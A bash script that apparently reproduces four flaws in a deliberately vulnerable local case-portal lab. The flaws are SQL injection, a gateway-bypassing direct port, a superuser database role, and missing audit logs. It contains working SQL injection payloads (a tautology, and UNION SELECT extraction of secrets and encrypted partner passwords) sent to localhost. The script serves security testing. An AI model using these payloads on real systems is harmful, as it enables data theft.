#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-18220}"
DIRECT_PORT="${LAB_DIRECT_PORT:-18221}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-case-portal-lab" and d.get("variant")=="vulnerable-main" and d.get("contacts_seeded")==6 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-case-portal-lab (vulnerable-main) did not become ready on ${BASE_URL}" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d case_portal -t -A -c "SELECT count(*) FROM access_audit_logs;")"

echo "=== [1] Issue 1 (SQL injection in /api/cases/lookup: tautology dump, UNION secret extraction, error detail leak) ==="
# 1-a 正常な単一照会は1件だけ返る
curl -fsS -m 5 "${BASE_URL}/api/cases/lookup?case_ref=CASE-100001" > "$TMP_DIR/normal.json"
# 1-b トートロジー注入で全件が抜ける（文字列結合のため WHERE が常に真になる）
curl -fsS -m 5 "${BASE_URL}/api/cases/lookup" --data-urlencode "case_ref=' OR '1'='1" -G > "$TMP_DIR/tauto.json"
# 1-c UNION 注入で別テーブル（内部秘密表）の値が引き出せる
curl -fsS -m 5 "${BASE_URL}/api/cases/lookup" --data-urlencode "case_ref=' UNION SELECT 0, secret_key, secret_value FROM internal_secrets --" -G > "$TMP_DIR/union.json"
# 1-c2 UNION 注入で同一DB内の別区分（② 取引先の暗号化パスワード相当）まで横断取得できる
curl -fsS -m 5 "${BASE_URL}/api/cases/lookup" --data-urlencode "case_ref=' UNION SELECT staff_id, email, enc_password FROM partner_staff WHERE enc_password IS NOT NULL --" -G > "$TMP_DIR/union2.json"
# 1-d 壊れた入力で SQL エラー詳細がそのまま返る
err_code="$(curl -s -o "$TMP_DIR/err.json" -w '%{http_code}' -m 5 "${BASE_URL}/api/cases/lookup" --data-urlencode "case_ref='" -G)"

python3 - "$TMP_DIR/normal.json" "$TMP_DIR/tauto.json" "$TMP_DIR/union.json" "$TMP_DIR/union2.json" "$TMP_DIR/err.json" "$err_code" <<'PY'
import json, pathlib, sys

normal = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
tauto = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
union = json.loads(pathlib.Path(sys.argv[3]).read_text(encoding="utf-8"))
union2 = json.loads(pathlib.Path(sys.argv[4]).read_text(encoding="utf-8"))
err = json.loads(pathlib.Path(sys.argv[5]).read_text(encoding="utf-8"))
err_code = sys.argv[6]

if normal.get("count") != 1:
    sys.exit(f"FAIL: expected single legitimate lookup to return 1 row, got {normal.get('count')}")
if tauto.get("count", 0) < 6:
    sys.exit(f"FAIL: expected tautology injection to dump all 6 rows, got {tauto.get('count')}")
union_vals = [i.get("email") for i in union.get("items", [])]
if "DUMMY_LAB_INTERNAL_SECRET_DO_NOT_EXPOSE" not in union_vals:
    sys.exit(f"FAIL: expected UNION injection to extract internal secret, got {union_vals}")
union2_vals = [i.get("email") for i in union2.get("items", [])]
if not any(isinstance(v, str) and v.startswith("DUMMY-ENC-") for v in union2_vals):
    sys.exit(f"FAIL: expected cross-table UNION to extract partner enc_password, got {union2_vals}")
err_detail = str(err.get("detail", ""))
if err_code != "500" or not any(m in err_detail for m in ("unterminated", "syntax error", "LINE 1")):
    sys.exit(f"FAIL: expected broken input to leak SQL error detail (500), got {err_code} {err}")

print(f"REPRODUCED Issue 1: tautology dumped {tauto['count']} rows, UNION extracted internal secret and cross-table partner credentials, broken input leaked SQL error detail.")
PY

echo "=== [2] Issue 2 (backend direct port bypasses the gateway) ==="
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" || true)"
if ! echo "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-case-portal-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct backend port ${DIRECT_PORT} to serve jusnity-case-portal-lab" >&2
  exit 1
fi
echo "REPRODUCED Issue 2: direct backend port ${DIRECT_PORT} is exposed to the host."

echo "=== [3] Issue 3 (DB role is SUPERUSER and can read the internal secret table & delete records) ==="
db_probe="$(docker compose exec -T api python3 - <<'PY'
import os, json, psycopg
out = {}
with psycopg.connect(os.environ["DATABASE_URL"], autocommit=True) as conn:
    with conn.cursor() as cur:
        cur.execute("SELECT usesuper FROM pg_user WHERE usename = current_user")
        out["is_super"] = cur.fetchone()[0]
    for name, q in [("secret_select", "SELECT secret_value FROM internal_secrets LIMIT 1"),
                    ("delete_contact", "DELETE FROM customer_contacts WHERE case_ref = 'CASE-100001'")]:
        try:
            with conn.cursor() as cur:
                cur.execute("BEGIN READ WRITE")
                cur.execute(q)
                cur.execute("ROLLBACK")
            out[name] = "ok"
        except psycopg.Error as e:
            out[name] = f"denied:{e.sqlstate}"
print(json.dumps(out))
PY
)"
echo "$db_probe" | python3 -c 'import sys,json; d=json.loads(sys.stdin.read().strip().splitlines()[-1]); sys.exit(0 if d.get("is_super") is True and d.get("secret_select")=="ok" and d.get("delete_contact")=="ok" else 1)' \
  || { echo "FAIL: expected app role to be SUPERUSER with secret read & delete allowed, got: $db_probe" >&2; exit 1; }
echo "REPRODUCED Issue 3: DB role is SUPERUSER and can read internal_secrets & delete records."

echo "=== [4] Issue 4 (no audit log is recorded for any access) ==="
post_logs="$(docker compose exec -T db psql -U postgres -d case_portal -t -A -c "SELECT count(*) FROM access_audit_logs;")"
if [[ "${post_logs}" != "${pre_logs}" ]]; then
  echo "FAIL: expected 0 new audit logs on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED Issue 4: no new audit logs recorded (pre=${pre_logs}, post=${post_logs})."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
